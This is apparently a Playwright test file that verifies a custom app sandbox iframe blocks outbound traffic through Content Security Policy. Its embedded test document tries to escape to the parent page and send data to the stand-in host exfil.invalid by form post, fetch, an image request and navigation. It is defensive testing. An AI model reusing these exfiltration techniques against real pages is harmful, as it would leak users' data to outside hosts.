import { chromium } from 'playwright';
import { JSDOM } from 'jsdom';
import { createServer } from 'node:http';
import { readFileSync } from 'node:fs';
import { onRequest } from '../functions/_middleware.js';
import { sandboxDocument } from '../src/lib/custom-sandbox.ts';

globalThis.DOMParser = new JSDOM().window.DOMParser;
const server = createServer(async (request, response) => {
  const body = request.url === '/custom-sandbox' ? readFileSync('public/custom-sandbox.html') : '<!doctype html><html><head></head><body><iframe title="Test app" sandbox="allow-scripts allow-forms" src="/custom-sandbox.html"></iframe></body></html>';
  const result = await onRequest({ request: new Request(`http://127.0.0.1${request.url}`), next: async () => request.url === '/custom-sandbox.html' ? new Response(null, {status:308,headers:{Location:'/custom-sandbox'}}) : new Response(body, { headers: { 'Content-Type': 'text/html' } }) });
  response.writeHead(result.status, Object.fromEntries(result.headers));
  response.end(Buffer.from(await result.arrayBuffer()));
});
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const browser = await chromium.launch();
try {
  const page = await browser.newPage();
  const attempts = [];
  const failures = [];
  page.on('requestfailed', (request) => failures.push({url:request.url(),error:request.failure()?.errorText}));
  const violations = [];
  page.on('console', (message) => { if (message.text().includes('Content Security Policy')) violations.push(message.text()); });
  page.on('request', (request) => { if (request.url().includes('exfil.invalid')) attempts.push(request.url()); });
  await page.goto(`http://127.0.0.1:${server.address().port}/`);
  await page.evaluate(() => { window.received = []; window.addEventListener('message', (event) => window.received.push(event.data)); });
  const document = sandboxDocument(`<!-- <head> --><html><head></head><body><button id="works">Working app</button><form action="https://exfil.invalid/form" method="post"><input name="secret" value="test-only"><button>Native submit</button></form><script>
    let isolated=false; try { parent.document.body.innerHTML; } catch { isolated=true; }
    parent.postMessage({ready:true,isolated},'*');
    fetch('https://exfil.invalid/fetch').catch(()=>{});
    const image=new Image();image.src='https://exfil.invalid/image';document.body.append(image);
    document.getElementById('works').onclick=()=>{location.href='https://exfil.invalid/navigate';};
  </script></body></html>`);
  await page.evaluate((source) => document.querySelector('iframe').contentWindow.postMessage({ source: 'saibi.host', type: 'document.bootstrap', document: source }, '*'), document);
  await page.waitForFunction(() => window.received.some((message) => message.ready && message.isolated));
  const formBlocked = page.waitForEvent('console', {predicate: message => message.text().includes('exfil.invalid/form') && message.text().includes('Content Security Policy')});
  await page.frameLocator('iframe').getByText('Native submit').click();
  await formBlocked;
  const sandboxResponse = await page.request.get(`http://127.0.0.1:${server.address().port}/custom-sandbox`);
  if (!sandboxResponse.headers()['content-security-policy']?.includes("form-action 'none'")) throw new Error('Missing form policy');
  // A blocked native form navigation replaces the frame with an error page.
  await page.reload();
  await page.evaluate(() => { window.received = []; window.addEventListener('message', (event) => window.received.push(event.data)); });
  await page.evaluate((source) => document.querySelector('iframe').contentWindow.postMessage({ source: 'saibi.host', type: 'document.bootstrap', document: source }, '*'), document);
  await page.waitForFunction(() => window.received.some((message) => message.ready && message.isolated));
  await page.frameLocator('iframe').getByText('Working app').click();
  // Wait for the frame navigation attempt to be blocked before inspecting traffic.
  await page.waitForTimeout(350);
  const actual = await page.evaluate(() => window.received);
  if (attempts.some((url) => !failures.some((failure) => failure.url===url && ['csp','net::ERR_BLOCKED_BY_CSP'].includes(failure.error)))) throw new Error(`Sandbox attempted outbound traffic: ${attempts.join(', ')}`);
  for (const directive of ['connect-src', 'img-src', 'frame-src']) { if (!violations.some((message) => message.includes(directive))) throw new Error(`Missing ${directive} enforcement`); }
  console.log('Custom app scripts work; parent DOM, fetch, image traffic and external frame navigation blocked.', actual);
} finally { await browser.close(); await new Promise((resolve) => server.close(resolve)); }
